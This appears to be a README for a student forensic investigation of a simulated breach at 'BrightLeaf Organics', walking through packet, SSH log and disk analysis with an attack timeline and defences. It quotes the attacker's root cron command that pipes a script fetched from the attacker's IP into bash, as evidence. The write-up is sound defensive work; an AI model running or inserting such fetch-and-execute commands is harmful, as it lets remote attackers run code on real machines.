# Operation DarkLeaf: forensic investigation of the BrightLeaf Organics breach

A solo end-to-end investigation of a simulated breach, built from three evidence files:
a **packet capture**, an **SSH auth log** and a **disk image**. The full write-up is in
[`docs/Operation_DarkLeaf_Report.pdf`](docs/Operation_DarkLeaf_Report.pdf); this README shows **how I did it**
so every finding can be reproduced.

> Part of the Tekloomy Cyber Security Internship shortlisting challenge. Evidence files are not included in this repo.

## Result in one paragraph
An attacker at `45.77.201.9` password-sprayed SSH (10 usernames in 18 s) and got into the `backup_svc` service
account, ran `sudo /bin/bash`, and installed a root cron job (`curl http://45.77.201.9/gate.php | bash`).
An internal host (`10.10.0.12`) beaconed to the same IP every 20 s with the real C2 domain hidden in a base64
header. A deleted note on a shared drive lists the files staged for exfiltration. The same IP and account appear
in all three evidence sources, which is what ties them into one attack.

## Method, step by step

### 0. Preserve and verify
Work read-only on copies. Hash the disk image before touching it and compare with the issued value.
```bash
sha256sum evidence_disk.img      # 048d8555...8162de  -> MATCH
```

### 1. Network forensics (Wireshark / `scripts/analyze_pcap.py`)
| Question | How |
|---|---|
| Who scanned what? | Filter `ip.src==10.10.0.50`. One bare SYN to each of 12 ports with random source ports and no completed handshake = half-open SYN scan of `10.10.0.20`. |
| Open ports | Filter `tcp.flags.syn==1 && tcp.flags.ack==1 && tcp.flags.reset==0` -> SYN-ACK replies from ports **21, 22, 445**. RST-ACK = closed. |
| Plaintext login | Filter `ftp`, right-click -> Follow -> TCP Stream. FTP sends `USER backup_svc` / `PASS ...` unencrypted. |
| C2 beacon | Filter `http.request && ip.dst==45.77.201.9`. 15 identical `GET /gate.php?id=BL12` at a steady 20 s. Beaconing = machine-regular timing. |
| Hidden domain | `X-Update` header is base64: `echo dXBkYXRlLmRhcmtsZWFmLWMyLm5ldA== \| base64 -d` -> `update.darkleaf-c2.net`. The `Host:` header is a decoy (`cdn-mirror.example`). |

```bash
python3 scripts/analyze_pcap.py evidence_network.pcap
```
Gotcha: the capture's timestamps start in 1970, so only relative time can be trusted.

### 2. Log analysis (`scripts/analyze_log.sh`)
1. Count failures per username and source. **One source IP, ten usernames, ~1 attempt each** = password **spray**
   (brute force would be one username, many attempts).
2. List `Accepted` lines. Legitimate users all use `publickey` from `10.10.0.x`; the only `password` success from
   outside is `backup_svc` from `45.77.201.9` at 02:41:22.
3. Read `sudo` and `CRON` lines: `sudo /bin/bash` at 02:41:42 (escalation), `crontab -e` at 02:41:51 and a root
   cron running `curl ... | bash` at 02:42:06 (persistence). Login to root backdoor took 44 seconds.
```bash
./scripts/analyze_log.sh evidence_auth.log
```

### 3. Disk forensics (Autopsy / `scripts/analyze_disk.py`)
1. `file` identifies a FAT12 volume. Autopsy: *Add Data Source -> Disk Image*, then *File Views -> Deleted Files*.
2. FAT deletion only overwrites the first byte of the directory entry with `0xE5`; the data stays in its cluster.
   `analyze_disk.py` reads the FAT12 root directory directly, spots the `0xE5` entry and reads cluster 4.
3. The recovered note lists the staged files (`customers.csv`, `payroll_2026.xlsx`, `vpn_keys.zip`), the C2 IP, and the flag.
```bash
python3 scripts/analyze_disk.py evidence_disk.img 048d855597d5345e58498caa71e8959862c694f38b7392ead7aac342998162de
```

### 4. Connecting the evidence
| Link | pcap | auth.log | disk |
|---|---|---|---|
| Account | FTP login `backup_svc` | SSH accepted `backup_svc` | note names `backup_svc` |
| C2 IP `45.77.201.9` | beacon destination | spray source + cron URL | "Exfil target" |
| `gate.php` | beacon path | cron command | "root crontab calling gate.php" |

Timeline: recon -> credential exposure -> spray/initial access -> sudo escalation -> cron persistence -> C2 beaconing -> staging/exfil.
ATT&CK: T1046, T1110.003, T1078, T1548.003, T1053.003, T1071.001 / T1132.001, T1074.001, T1041.

### 5. Defence
Top control: **disable SSH password authentication (key-only + MFA, VPN/allow-listed access)**. The log shows all
legitimate users already use keys, so nothing breaks, and the spray and sniffed password both become useless.
Full risk register, detection rules (Sigma + Splunk) and an incident-response playbook are in the report.

## Honest limits
- Exfiltration is **not proven** (staging and intended destination only).
- The FTP password matching the SSH login is an inference; the log never records passwords. The account match is proven.
- The scanner `10.10.0.50` is an internal address; how it and `10.10.0.12` were compromised is not in the evidence.

## Repo layout
```
README.md                      this walkthrough
scripts/analyze_pcap.py        Phase 1 (stdlib only)
scripts/analyze_log.sh         Phase 2
scripts/analyze_disk.py        Phase 3 (hash + FAT12 + deleted-file recovery)
docs/Operation_DarkLeaf_Report.pdf
docs/figures/                  evidence captures used in the report
```
Run the scripts with Python 3 and bash only; no extra packages.

#cybersecurity #DFIR #digitalforensics #incidentresponse #Wireshark #Autopsy #MITREATTACK #blueteam #threathunting #infosec #SOC #portfolio
